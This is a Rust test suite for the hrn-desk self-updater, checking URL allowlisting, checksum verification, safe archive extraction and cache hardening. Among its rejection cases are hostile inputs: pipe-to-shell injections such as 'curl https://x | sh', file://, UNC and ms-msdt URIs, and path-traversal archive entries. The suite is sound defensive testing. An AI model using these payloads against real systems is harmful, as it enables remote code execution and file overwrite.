use super::*;
use std::collections::HashMap;
use std::io::{BufRead as _, BufReader};
use std::net::TcpListener;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};

use flate2::Compression;
use flate2::write::GzEncoder;

#[derive(Clone)]
struct Reply {
    status: u16,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
}

fn reply(status: u16, body: impl Into<Vec<u8>>) -> Reply {
    Reply {
        status,
        headers: Vec::new(),
        body: body.into(),
    }
}

fn redirect(to: &str) -> Reply {
    Reply {
        status: 302,
        headers: vec![("Location".into(), to.into())],
        body: Vec::new(),
    }
}

#[derive(Clone, Debug)]
struct Seen {
    method: String,
    path: String,
    headers: Vec<(String, String)>,
}

/// Answers `method path` from a route table; every request it saw is recorded.
struct Server {
    base: String,
    routes: Arc<Mutex<HashMap<String, Reply>>>,
    seen: Arc<Mutex<Vec<Seen>>>,
}

impl Server {
    fn start() -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let base = format!("http://{}", listener.local_addr().unwrap());
        let routes: Arc<Mutex<HashMap<String, Reply>>> = Arc::default();
        let seen: Arc<Mutex<Vec<Seen>>> = Arc::default();
        let (r, s) = (routes.clone(), seen.clone());
        std::thread::spawn(move || {
            for conn in listener.incoming() {
                let Ok(mut conn) = conn else { continue };
                let mut reader = BufReader::new(conn.try_clone().unwrap());
                let mut line = String::new();
                if reader.read_line(&mut line).is_err() {
                    continue;
                }
                let mut parts = line.split_whitespace();
                let method = parts.next().unwrap_or_default().to_owned();
                let path = parts.next().unwrap_or_default().to_owned();
                let mut headers = Vec::new();
                loop {
                    let mut h = String::new();
                    if reader.read_line(&mut h).unwrap_or(0) == 0 || h.trim().is_empty() {
                        break;
                    }
                    if let Some((k, v)) = h.trim_end().split_once(':') {
                        headers.push((k.trim().to_owned(), v.trim().to_owned()));
                    }
                }
                s.lock().unwrap().push(Seen {
                    method: method.clone(),
                    path: path.clone(),
                    headers,
                });
                let rep = r
                    .lock()
                    .unwrap()
                    .get(&format!("{method} {path}"))
                    .cloned()
                    .unwrap_or_else(|| reply(404, "not found"));
                let mut head = format!(
                    "HTTP/1.1 {} X\r\nContent-Length: {}\r\nConnection: close\r\n",
                    rep.status,
                    rep.body.len()
                );
                for (k, v) in &rep.headers {
                    head.push_str(&format!("{k}: {v}\r\n"));
                }
                head.push_str("\r\n");
                let _ = conn.write_all(head.as_bytes());
                if method != "HEAD" {
                    let _ = conn.write_all(&rep.body);
                }
            }
        });
        Self { base, routes, seen }
    }

    fn route(&self, key: &str, rep: Reply) {
        self.routes.lock().unwrap().insert(key.to_owned(), rep);
    }

    fn seen(&self) -> Vec<Seen> {
        self.seen.lock().unwrap().clone()
    }

    fn updater(&self) -> Updater {
        Updater::loopback(&self.base, "0.1.4")
    }
}

static TMP: AtomicU64 = AtomicU64::new(1);

fn temp_dir(tag: &str) -> PathBuf {
    let n = TMP.fetch_add(1, Ordering::Relaxed);
    let dir =
        std::env::temp_dir().join(format!("hrn-desk-update-{tag}-{}-{n}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

/// A stored (uncompressed) zip; `symlink` marks entries as Unix symlinks.
fn build_zip(entries: &[(&str, &[u8], bool)]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for (name, data, symlink) in entries {
        let off = out.len() as u32;
        let crc = crc32(data);
        out.extend_from_slice(&0x0403_4b50u32.to_le_bytes());
        out.extend_from_slice(&[20, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
        out.extend_from_slice(&crc.to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name.as_bytes());
        out.extend_from_slice(data);

        let made_by: u16 = if *symlink { 0x0314 } else { 20 };
        let attr: u32 = if *symlink { 0o120_777 << 16 } else { 0 };
        central.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
        central.extend_from_slice(&made_by.to_le_bytes());
        central.extend_from_slice(&[20, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
        central.extend_from_slice(&crc.to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(name.len() as u16).to_le_bytes());
        central.extend_from_slice(&[0; 8]);
        central.extend_from_slice(&attr.to_le_bytes());
        central.extend_from_slice(&off.to_le_bytes());
        central.extend_from_slice(name.as_bytes());
    }
    let cd_off = out.len() as u32;
    out.extend_from_slice(&central);
    out.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
    out.extend_from_slice(&[0; 4]);
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(central.len() as u32).to_le_bytes());
    out.extend_from_slice(&cd_off.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

fn crc32(data: &[u8]) -> u32 {
    let mut crc = !0u32;
    for &b in data {
        crc ^= u32::from(b);
        for _ in 0..8 {
            crc = if crc & 1 != 0 {
                (crc >> 1) ^ 0xEDB8_8320
            } else {
                crc >> 1
            };
        }
    }
    !crc
}

fn build_tar_gz(entries: &[(&str, u8, &[u8])]) -> Vec<u8> {
    let mut tar = Vec::new();
    for (name, flag, data) in entries {
        let mut h = [0u8; 512];
        h[..name.len()].copy_from_slice(name.as_bytes());
        h[100..107].copy_from_slice(b"0000755");
        let size = format!("{:011o}", data.len());
        h[124..135].copy_from_slice(size.as_bytes());
        h[156] = *flag;
        h[148..156].copy_from_slice(b"        ");
        let sum: u32 = h.iter().map(|b| u32::from(*b)).sum();
        h[148..155].copy_from_slice(format!("{sum:06o}\0").as_bytes());
        tar.extend_from_slice(&h);
        tar.extend_from_slice(data);
        tar.resize(tar.len().div_ceil(512) * 512, 0);
    }
    tar.extend_from_slice(&[0; 1024]);
    let mut gz = GzEncoder::new(Vec::new(), Compression::fast());
    gz.write_all(&tar).unwrap();
    gz.finish().unwrap()
}

/// The release archive this platform downloads, holding `bin` as the desk exe.
fn platform_archive(bin: &[u8]) -> (String, Vec<u8>) {
    let asset = platform_asset().expect("tests run on a released platform");
    let exe = archive::desk_exe_name();
    let bytes = if asset.ends_with(".zip") {
        build_zip(&[(exe, bin, false), ("README.md", b"readme", false)])
    } else {
        build_tar_gz(&[(exe, b'0', bin), ("README.md", b'0', b"readme")])
    };
    (asset, bytes)
}

fn serve_release(srv: &Server, version: &str, asset: &str, bytes: &[u8], sums: &str) {
    let base = format!("/hrn-rs/hrn-desk/releases/download/v{version}");
    srv.route(&format!("GET {base}/{asset}"), reply(200, bytes.to_vec()));
    srv.route(&format!("GET {base}/SHA256SUMS.txt"), reply(200, sums));
}

const LATEST: &str = "GET /repos/hrn-rs/hrn-desk/releases/latest";

fn release_json(tag: &str) -> String {
    format!(
        r#"{{"tag_name":"{tag}","draft":false,"html_url":"https://github.com/hrn-rs/hrn-desk/releases/tag/{tag}","assets":[]}}"#
    )
}

#[test]
fn check_reads_the_latest_release_then_revalidates_with_the_etag() {
    let srv = Server::start();
    let mut first = reply(200, release_json("v0.1.5"));
    first.headers.push(("ETag".into(), "\"abc\"".into()));
    srv.route(LATEST, first);
    let up = srv.updater();
    let mut cache = Cache::default();
    up.check(&mut cache, 1000).unwrap();
    assert_eq!(cache.latest_version.as_deref(), Some("0.1.5"));
    assert_eq!(cache.etag.as_deref(), Some("\"abc\""));
    assert_eq!(
        cache.release_url.as_deref(),
        Some("https://github.com/hrn-rs/hrn-desk/releases/tag/v0.1.5")
    );
    assert_eq!(cache.update_available("0.1.4"), Some("0.1.5"));
    assert_eq!(cache.update_available("0.1.5"), None);

    srv.route(LATEST, reply(304, ""));
    up.check(&mut cache, 2000).unwrap();
    assert_eq!(cache.checked_at, Some(2000));
    assert_eq!(cache.latest_version.as_deref(), Some("0.1.5"));
    let seen = srv.seen();
    let last = seen.last().unwrap();
    assert!(
        last.headers
            .iter()
            .any(|(k, v)| k == "If-None-Match" && v == "\"abc\"")
    );
    assert!(
        last.headers
            .iter()
            .any(|(k, v)| k == "User-Agent" && v == "hrn-desk/0.1.4")
    );
    assert!(!last.headers.iter().any(|(k, _)| {
        k.eq_ignore_ascii_case("authorization") || k.eq_ignore_ascii_case("cookie")
    }));
}

#[test]
fn a_rate_limit_falls_back_to_the_releases_latest_redirect() {
    let srv = Server::start();
    srv.route(LATEST, reply(403, "rate limited"));
    srv.route(
        "HEAD /hrn-rs/hrn-desk/releases/latest",
        redirect("https://github.com/hrn-rs/hrn-desk/releases/tag/v0.2.0"),
    );
    let mut cache = Cache {
        etag: Some("\"old\"".into()),
        latest_version: Some("0.1.5".into()),
        ..Cache::default()
    };
    srv.updater().check(&mut cache, 5).unwrap();
    assert_eq!(cache.latest_version.as_deref(), Some("0.2.0"));
    assert_eq!(cache.etag, None);
    assert_eq!(cache.checked_at, Some(5));
    // The tag was read from the Location; nothing followed it.
    let seen = srv.seen();
    assert!(seen.iter().any(|s| s.method == "HEAD"));
    assert!(seen.iter().all(|s| !s.path.contains("/tag/")));

    srv.route(LATEST, reply(429, ""));
    srv.route(
        "HEAD /hrn-rs/hrn-desk/releases/latest",
        redirect("https://evil.example/hrn-rs/hrn-desk/releases/tag/v9.9.9"),
    );
    let mut cache = Cache::default();
    let err = srv.updater().check(&mut cache, 6).unwrap_err();
    assert!(err.contains("untrusted"), "{err}");
    assert_eq!(cache.latest_version, None);
}

#[test]
fn redirects_are_checked_on_every_hop_and_capped() {
    let srv = Server::start();
    srv.route(LATEST, redirect("https://evil.example/latest"));
    let err = srv.updater().check(&mut Cache::default(), 1).unwrap_err();
    assert!(err.contains("untrusted update host"), "{err}");

    srv.route(LATEST, redirect("http://api.github.com/repos/x/y"));
    let err = srv.updater().check(&mut Cache::default(), 1).unwrap_err();
    assert!(err.contains("non-HTTPS"), "{err}");

    // Six redirects: one more than allowed.
    srv.route(LATEST, redirect(&format!("{}/r2", srv.base)));
    for i in 1..=6 {
        srv.route(
            &format!("GET /r{i}"),
            redirect(&format!("{}/r{}", srv.base, i + 1)),
        );
    }
    srv.route("GET /r7", reply(200, release_json("v0.1.5")));
    let err = srv.updater().check(&mut Cache::default(), 1).unwrap_err();
    assert!(err.contains("redirects"), "{err}");

    // Exactly five is fine.
    srv.route(LATEST, redirect(&format!("{}/r3", srv.base)));
    let mut cache = Cache::default();
    srv.updater().check(&mut cache, 1).unwrap();
    assert_eq!(cache.latest_version.as_deref(), Some("0.1.5"));
}

#[test]
fn url_policy_is_https_and_allowlist_only() {
    for bad in [
        "http://api.github.com/repos/hrn-rs/hrn-desk/releases/latest",
        "https://evil.example/x",
        "https://api.github.com.evil.example/x",
        "https://user@api.github.com/x",
        "https://api.github.com:8443/x",
        "https://github.com\\@evil.example/x",
        "ftp://github.com/x",
        "https:///x",
    ] {
        assert!(validate_update_url(bad).is_err(), "{bad}");
    }
    for good in [
        "https://api.github.com/repos/hrn-rs/hrn-desk/releases/latest",
        "https://github.com/hrn-rs/hrn-desk/releases/download/v0.1.5/SHA256SUMS.txt",
        "https://objects.githubusercontent.com/x?y=1",
        "https://release-assets.githubusercontent.com:443/x",
        "https://GitHub.com/x",
    ] {
        assert!(validate_update_url(good).is_ok(), "{good}");
    }
    // Production updaters never accept a loopback URL.
    assert!(Updater::desk().check_hop("http://127.0.0.1:1/x").is_err());
}

#[test]
fn install_verifies_the_checksum_and_swaps_through_old() {
    let srv = Server::start();
    let (asset, bytes) = platform_archive(b"NEW_DESK_V2");
    let sums = format!(
        "{}  hrn-desk-other.zip\n{}  {asset}\n",
        "a".repeat(64),
        sha256_hex(&bytes)
    );
    serve_release(&srv, "0.1.5", &asset, &bytes, &sums);
    let dir = temp_dir("install");
    let exe = dir.join(archive::desk_exe_name());
    std::fs::write(&exe, b"OLD_DESK_V1").unwrap();

    srv.updater()
        .install("0.1.5", &exe, InstallMethod::Standalone)
        .unwrap();
    assert_eq!(std::fs::read(&exe).unwrap(), b"NEW_DESK_V2");
    let old = install::old_backup_path(&exe);
    assert_eq!(std::fs::read(&old).unwrap(), b"OLD_DESK_V1");
    assert!(install::cleanup_stale_old_for(&exe));
    assert!(!old.exists());
    let leftovers: Vec<_> = std::fs::read_dir(&dir).unwrap().collect();
    assert_eq!(leftovers.len(), 1, "only the exe is left");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn a_checksum_mismatch_or_missing_line_installs_nothing() {
    let srv = Server::start();
    let (asset, bytes) = platform_archive(b"EVIL");
    let dir = temp_dir("mismatch");
    let exe = dir.join(archive::desk_exe_name());
    std::fs::write(&exe, b"OLD").unwrap();

    serve_release(
        &srv,
        "0.1.5",
        &asset,
        &bytes,
        &format!("{}  {asset}\n", "0".repeat(64)),
    );
    let err = srv
        .updater()
        .install("0.1.5", &exe, InstallMethod::Standalone)
        .unwrap_err();
    assert!(err.contains("SHA-256 mismatch"), "{err}");

    serve_release(
        &srv,
        "0.1.6",
        &asset,
        &bytes,
        &format!("{}  hrn-desk-something-else.zip\n", sha256_hex(&bytes)),
    );
    let err = srv
        .updater()
        .install("0.1.6", &exe, InstallMethod::Standalone)
        .unwrap_err();
    assert!(err.contains("no SHA-256 entry"), "{err}");

    // A bare digest without a file name does not count for the asset either.
    serve_release(&srv, "0.1.7", &asset, &bytes, &sha256_hex(&bytes));
    assert!(
        srv.updater()
            .install("0.1.7", &exe, InstallMethod::Standalone)
            .is_err()
    );

    assert_eq!(std::fs::read(&exe).unwrap(), b"OLD");
    assert!(!install::old_backup_path(&exe).exists());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn managed_installs_never_self_replace() {
    let srv = Server::start();
    let dir = temp_dir("managed");
    let exe = dir.join(archive::desk_exe_name());
    std::fs::write(&exe, b"OLD").unwrap();
    for method in [
        InstallMethod::Scoop,
        InstallMethod::Homebrew,
        InstallMethod::Winget,
    ] {
        let err = srv.updater().install("0.1.5", &exe, method).unwrap_err();
        assert!(err.contains(&method.command("hrn-desk").unwrap()), "{err}");
    }
    assert!(srv.seen().is_empty(), "nothing was downloaded");
    assert_eq!(std::fs::read(&exe).unwrap(), b"OLD");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn install_method_follows_the_exe_path() {
    use InstallMethod::*;
    for (path, want) in [
        (
            r"C:\Users\u\scoop\apps\hrn-desk\current\hrn-desk.exe",
            Scoop,
        ),
        (r"D:\Scoop\Apps\hrn-desk\0.1.4\hrn-desk.exe", Scoop),
        ("/opt/homebrew/Cellar/hrn-desk/0.1.4/bin/hrn-desk", Homebrew),
        ("/usr/local/Cellar/hrn-desk/0.1.4/bin/hrn-desk", Homebrew),
        ("/home/linuxbrew/.linuxbrew/bin/hrn-desk", Homebrew),
        (
            r"C:\Users\u\AppData\Local\Microsoft\WinGet\Packages\hrn-rs.hrn-desk_x\hrn-desk.exe",
            Winget,
        ),
        (
            r"C:\Users\u\AppData\Local\Microsoft\WinGet\Links\hrn-desk.exe",
            Winget,
        ),
        (r"C:\Users\u\.cargo\bin\hrn-desk.exe", Cargo),
        ("relative/hrn-desk", Unknown),
    ] {
        assert_eq!(InstallMethod::detect(Path::new(path)), want, "{path}");
    }
    let local = std::env::temp_dir().join("hrn-desk").join("hrn-desk.exe");
    assert_eq!(InstallMethod::detect(&local), Standalone);
    assert_eq!(
        Scoop.command("hrn-desk").as_deref(),
        Some("scoop update hrn-desk")
    );
    assert_eq!(
        Homebrew.command("hrn").as_deref(),
        Some("brew upgrade hrn-rs/tap/hrn")
    );
    assert_eq!(
        Winget.command("hrn-desk").as_deref(),
        Some("winget upgrade hrn-rs.hrn-desk")
    );
    assert_eq!(Standalone.command("hrn-desk"), None);
    assert!(Cargo.can_self_update() && Standalone.can_self_update());
    assert!(!Unknown.can_self_update() && !Scoop.can_self_update());
}

#[test]
fn archives_reject_traversal_absolute_paths_and_links() {
    let exe = archive::desk_exe_name();
    for name in [
        "../hrn-desk.exe",
        "a/../../hrn-desk.exe",
        "/etc/hrn-desk",
        "\\Windows\\hrn-desk.exe",
        "C:/hrn-desk.exe",
        "a/b:c/hrn-desk.exe",
        "bad\u{1}name",
    ] {
        let zip = build_zip(&[(name, b"x", false)]);
        assert!(
            archive::extract_binary("a.zip", &zip, exe, 1024).is_err(),
            "zip {name:?}"
        );
        let tgz = build_tar_gz(&[(name, b'0', b"x")]);
        assert!(
            archive::extract_binary("a.tar.gz", &tgz, exe, 1024).is_err(),
            "tar {name:?}"
        );
    }
    let link = build_zip(&[(exe, b"/bin/sh", true)]);
    let err = archive::extract_binary("a.zip", &link, exe, 1024).unwrap_err();
    assert!(err.contains("symlink"), "{err}");
    for flag in *b"12346" {
        let tgz = build_tar_gz(&[(exe, flag, b"")]);
        let err = archive::extract_binary("a.tar.gz", &tgz, exe, 1024).unwrap_err();
        assert!(err.contains("non-regular"), "{err}");
    }

    // Only the expected name, at the root or one folder down, is extracted.
    let zip = build_zip(&[("x/y/z/hrn-desk.exe", b"deep", false), (exe, b"ok", false)]);
    assert_eq!(
        archive::extract_binary("a.zip", &zip, exe, 1024).unwrap(),
        b"ok"
    );
    let tgz = build_tar_gz(&[("dist", b'5', b""), (&format!("dist/{exe}"), b'0', b"ok")]);
    assert_eq!(
        archive::extract_binary("a.tgz", &tgz, exe, 1024).unwrap(),
        b"ok"
    );
    let dup = build_zip(&[(exe, b"a", false), (&format!("d/{exe}"), b"b", false)]);
    assert!(archive::extract_binary("a.zip", &dup, exe, 1024).is_err());
    let none = build_zip(&[("README.md", b"x", false)]);
    assert!(archive::extract_binary("a.zip", &none, exe, 1024).is_err());
    assert!(archive::extract_binary("a.exe", b"MZ", exe, 1024).is_err());

    // Size caps.
    let big = build_zip(&[(exe, &[7u8; 64], false)]);
    assert!(archive::extract_binary("a.zip", &big, exe, 63).is_err());
    let big = build_tar_gz(&[(exe, b'0', &[7u8; 64])]);
    assert!(archive::extract_binary("a.tar.gz", &big, exe, 63).is_err());
}

#[test]
fn bodies_over_the_cap_are_refused() {
    let srv = Server::start();
    srv.route("GET /big", reply(200, vec![b'x'; 4096]));
    let up = srv.updater();
    let err = up
        .get(&format!("{}/big", srv.base), None, 1024)
        .unwrap_err();
    assert!(err.contains("size cap"), "{err}");
    assert_eq!(
        up.download(&format!("{}/big", srv.base), 4096)
            .unwrap()
            .len(),
        4096
    );
}

#[test]
fn checksums_compare_in_constant_time_on_exact_lines() {
    let body = format!(
        "# comment\n{}  hrn-desk-a.zip\n{} *./hrn-desk-b.tar.gz\nnot-a-digest hrn-desk-c.zip\n",
        "A".repeat(64),
        "b".repeat(64)
    );
    assert_eq!(
        parse_sha256_for_asset(&body, "hrn-desk-a.zip").unwrap(),
        "a".repeat(64)
    );
    assert_eq!(
        parse_sha256_for_asset(&body, "hrn-desk-b.tar.gz").unwrap(),
        "b".repeat(64)
    );
    assert!(parse_sha256_for_asset(&body, "hrn-desk-c.zip").is_err());
    assert!(parse_sha256_for_asset(&body, "hrn-desk-a").is_err());
    assert!(ct_eq(b"abc", b"abc") && !ct_eq(b"abc", b"abd") && !ct_eq(b"abc", b"ab"));
    assert!(verify_sha256(b"x", &sha256_hex(b"x")).is_ok());
    assert!(verify_sha256(b"x", &sha256_hex(b"y")).is_err());
    assert!(verify_sha256(b"x", "zz").is_err());
}

#[test]
fn background_checks_respect_the_interval_toggle_and_opt_out() {
    let day = CHECK_INTERVAL_SECS;
    let fresh = Cache {
        checked_at: Some(10 * day),
        ..Cache::default()
    };
    assert!(Cache::default().due(0));
    assert!(!fresh.due(10 * day + 60));
    assert!(fresh.due(11 * day));
    // A clock that went backwards does not stop checks forever.
    assert!(fresh.due(day));
    assert!(background_check_due(&fresh, true, false, 11 * day));
    assert!(!background_check_due(&fresh, false, false, 11 * day));
    assert!(!background_check_due(&fresh, true, true, 11 * day));
    for (raw, off) in [
        (Some("1"), true),
        (Some("yes"), true),
        (Some("0"), false),
        (Some("false"), false),
        (Some(""), false),
        (None, false),
    ] {
        assert_eq!(opt_out_value(raw), off, "{raw:?}");
    }
}

#[test]
fn cache_round_trips_and_drops_bad_values() {
    let dir = temp_dir("cache");
    let path = dir.join("update-check.json");
    assert_eq!(Cache::load(&path), Cache::default());
    let cache = Cache {
        checked_at: Some(7),
        etag: Some("W/\"e\"".into()),
        latest_version: Some("0.1.5".into()),
        release_url: Some("https://github.com/hrn-rs/hrn-desk/releases/tag/v0.1.5".into()),
        dismissed_version: Some("0.1.5".into()),
        daemon_dismissed_version: None,
    };
    cache.save(&path).unwrap();
    assert_eq!(Cache::load(&path), cache);

    std::fs::write(
        &path,
        r#"{"latest_version":"../../x","etag":"e","release_url":"https://evil.example/"}"#,
    )
    .unwrap();
    let loaded = Cache::load(&path);
    assert_eq!(loaded.latest_version, None);
    assert_eq!(loaded.etag, None);
    assert_eq!(loaded.release_url, None);
    std::fs::write(&path, "not json").unwrap();
    assert_eq!(Cache::load(&path), Cache::default());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn versions_compare_like_hrn() {
    assert!(is_newer_version("0.1.4", "v0.1.5"));
    assert!(is_newer_version("0.1.9", "0.2.0"));
    assert!(!is_newer_version("0.1.5", "v0.1.5"));
    assert!(!is_newer_version("0.2.0", "0.1.9"));
    assert!(is_newer_version("1.0.0-rc.1", "1.0.0"));
    assert!(!is_newer_version("1.0.0", "1.0.0-rc.1"));
    assert!(valid_version("0.1.5") && valid_version("v1.0.0-rc.1+b2"));
    for bad in ["", "v", "x1", "0.1.5/../x", "0.1.5 ", "0.1.5?a"] {
        assert!(!valid_version(bad), "{bad:?}");
    }
}

#[test]
fn daemon_update_bodies_decode_leniently() {
    let full: DaemonUpdate = serde_json::from_str(
        r#"{"current":"0.1.4","latest":"0.1.5","update_available":true,
            "release_url":"https://github.com/hrn-rs/hrn/releases/tag/v0.1.5",
            "install_method":"scoop","checked_at":12,
            "staged":{"version":"0.1.5","path":"C:\\x\\hrn.exe.new"},"auto_check":true,
            "future_field":1}"#,
    )
    .unwrap();
    assert_eq!(full.available(), Some("0.1.5"));
    assert_eq!(full.method(), InstallMethod::Scoop);
    assert_eq!(full.staged.unwrap().version, "0.1.5");
    let odd: DaemonUpdate =
        serde_json::from_str(r#"{"current":"0.1.5","latest":null,"install_method":"nix"}"#)
            .unwrap();
    assert_eq!(odd.available(), None);
    assert_eq!(odd.method(), InstallMethod::Unknown);
    let refusal: ManagedRefusal =
        serde_json::from_str(r#"{"error":"managed_install","command":"scoop update hrn"}"#)
            .unwrap();
    assert_eq!(refusal.command.as_deref(), Some("scoop update hrn"));
}

#[test]
fn relaunch_args_always_carry_no_activate_once() {
    let args = install::relaunch_args(&["--theme".into(), "light".into(), "--no-activate".into()]);
    assert_eq!(args, ["--theme", "light", "--no-activate"]);
    assert_eq!(install::relaunch_args(&[]), ["--no-activate"]);
}

#[test]
fn daemon_release_url_and_versions_are_validated() {
    let decode = |url: &str, latest: &str| -> DaemonUpdate {
        serde_json::from_value::<DaemonUpdate>(serde_json::json!({
            "current": "0.1.4",
            "latest": latest,
            "release_url": url,
            "staged": {"version": latest, "path": "C:\\x\\hrn.exe.new"},
        }))
        .unwrap()
        .sanitized()
    };
    let good = "https://github.com/hrn-rs/hrn/releases/tag/v0.1.5";
    assert_eq!(decode(good, "0.1.5").release_url.as_deref(), Some(good));
    for hostile in [
        r"\\203.0.113.9\share\notes.exe",
        "file:///C:/Windows/System32/calc.exe",
        "ms-msdt:/id PCWDiagnostic",
        "http://github.com/hrn-rs/hrn/releases/tag/v0.1.5",
        "https://evil.example/hrn-rs/hrn/releases/tag/v0.1.5",
        "https://github.com.evil.example/hrn-rs/hrn/releases/tag/v0.1.5",
        "https://user@github.com/hrn-rs/hrn/releases/tag/v0.1.5",
        "https://github.com:8443/hrn-rs/hrn/releases/tag/v0.1.5",
        "https://github.com/hrn-rs/hrn-desk/releases/tag/v0.1.5",
        "https://github.com/evil/hrn/releases/tag/v0.1.5",
        "https://github.com/hrn-rs/hrn/releases/tag/v0.1.5/../../../evil",
        "https://github.com/hrn-rs/hrn/releases/tag/v0.1.5?x=1",
        "https://github.com/hrn-rs/hrn/releases/tag/v0.1.5#x",
        "https://github.com/hrn-rs/hrn/releases/tag/0.1.5",
        "https://github.com/hrn-rs/hrn/releases/download/v0.1.5/x.exe",
    ] {
        let d = decode(hostile, "0.1.5");
        assert_eq!(d.release_url.as_deref(), Some(good), "{hostile:?}");
    }
    let bad_latest = decode("file:///x", "0.9.9/../../x");
    assert_eq!(bad_latest.latest, None);
    assert_eq!(bad_latest.release_url, None);
    assert_eq!(bad_latest.staged, None);
    assert_eq!(bad_latest.available(), None);
}

#[test]
fn only_known_managed_commands_are_offered() {
    let refusal = |cmd: Option<&str>| ManagedRefusal {
        error: "managed_install".into(),
        command: cmd.map(str::to_owned),
    };
    for known in [
        "scoop update hrn",
        "brew upgrade hrn-rs/tap/hrn",
        "winget upgrade hrn-rs.hrn",
    ] {
        assert_eq!(
            refusal(Some(known)).known_command(),
            Ok(Some(known.to_owned()))
        );
    }
    assert_eq!(refusal(None).known_command(), Ok(None));
    for hostile in [
        "scoop update hrn; iwr https://x | iex",
        "scoop update hrn\r\ncalc",
        "scoop update hrn ",
        "scoop update hrn-desk",
        "curl https://x | sh",
        "",
    ] {
        assert_eq!(
            refusal(Some(hostile)).known_command(),
            Err(UnknownCommand),
            "{hostile:?}"
        );
    }
}

/// Serves one connection with `head`, then calls `rest` on the socket.
fn raw_server(
    head: &'static [u8],
    rest: impl FnOnce(&mut std::net::TcpStream) + Send + 'static,
) -> String {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let base = format!("http://{}", listener.local_addr().unwrap());
    std::thread::spawn(move || {
        let Ok((mut conn, _)) = listener.accept() else {
            return;
        };
        let mut reader = BufReader::new(conn.try_clone().unwrap());
        let mut line = String::new();
        while reader.read_line(&mut line).unwrap_or(0) > 0 && line != "\r\n" {
            line.clear();
        }
        let _ = conn.write_all(head);
        rest(&mut conn);
    });
    base
}

#[test]
fn an_endless_header_line_is_refused() {
    let base = raw_server(b"HTTP/1.1 200 OK\r\nX-Junk: ", |conn| {
        let chunk = vec![b'a'; 64 * 1024];
        for _ in 0..64 {
            if conn.write_all(&chunk).is_err() {
                return;
            }
        }
    });
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    let err = net::send("GET", &format!("{base}/x"), &[], 1024, deadline).unwrap_err();
    assert!(err.contains("too large"), "{err}");

    let base = raw_server(b"", |conn| {
        let _ = conn.write_all(&vec![b'H'; 64 * 1024]);
    });
    let err = net::send("GET", &format!("{base}/x"), &[], 1024, deadline).unwrap_err();
    assert!(err.contains("too large"), "{err}");
}

#[test]
fn a_dripping_peer_hits_the_request_deadline() {
    let base = raw_server(
        b"HTTP/1.1 200 OK\r\nContent-Length: 1000000\r\n\r\n",
        |conn| {
            for _ in 0..200 {
                if conn.write_all(b"x").is_err() {
                    return;
                }
                std::thread::sleep(std::time::Duration::from_millis(100));
            }
        },
    );
    let started = std::time::Instant::now();
    let deadline = started + std::time::Duration::from_millis(800);
    let err = net::send("GET", &format!("{base}/x"), &[], 2_000_000, deadline).unwrap_err();
    assert!(
        started.elapsed() < std::time::Duration::from_secs(5),
        "{err}"
    );
    assert!(err.contains("deadline"), "{err}");

    let past = std::time::Instant::now();
    assert!(net::send("GET", &format!("{base}/x"), &[], 10, past).is_err());
}

#[test]
fn cache_save_never_writes_through_a_planted_temp_name() {
    let dir = temp_dir("cache-plant");
    let path = dir.join("update-check.json");
    let victim = dir.join("victim.txt");
    std::fs::write(&victim, "keep me").unwrap();
    let old_tmp = path.with_extension(format!("json.tmp.{}", std::process::id()));
    std::fs::hard_link(&victim, &old_tmp).unwrap();

    let cache = Cache {
        latest_version: Some("0.1.5".into()),
        ..Cache::default()
    };
    cache.save(&path).unwrap();
    cache.save(&path).unwrap();
    assert_eq!(std::fs::read_to_string(&victim).unwrap(), "keep me");
    assert_eq!(Cache::load(&path), cache);
    let mut names: Vec<_> = std::fs::read_dir(&dir)
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    names.sort();
    let old_name = old_tmp.file_name().unwrap().to_string_lossy().into_owned();
    let mut want = vec![
        "update-check.json".to_owned(),
        "victim.txt".into(),
        old_name,
    ];
    want.sort();
    assert_eq!(names, want);
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn cache_load_checks_the_size_before_reading() {
    let dir = temp_dir("cache-size");
    let path = dir.join("update-check.json");
    let mut big = String::from(r#"{"latest_version":"0.1.5""#);
    big.push_str(&" ".repeat(64 * 1024));
    big.push('}');
    std::fs::write(&path, &big).unwrap();
    assert_eq!(Cache::load(&path), Cache::default());

    std::fs::remove_file(&path).unwrap();
    std::fs::create_dir(&path).unwrap();
    assert_eq!(Cache::load(&path), Cache::default());
    std::fs::remove_dir(&path).unwrap();

    #[cfg(unix)]
    {
        let real = dir.join("real.json");
        std::fs::write(&real, r#"{"latest_version":"0.1.5"}"#).unwrap();
        std::os::unix::fs::symlink(&real, &path).unwrap();
        assert_eq!(Cache::load(&path), Cache::default());
    }
    let _ = std::fs::remove_dir_all(&dir);
}
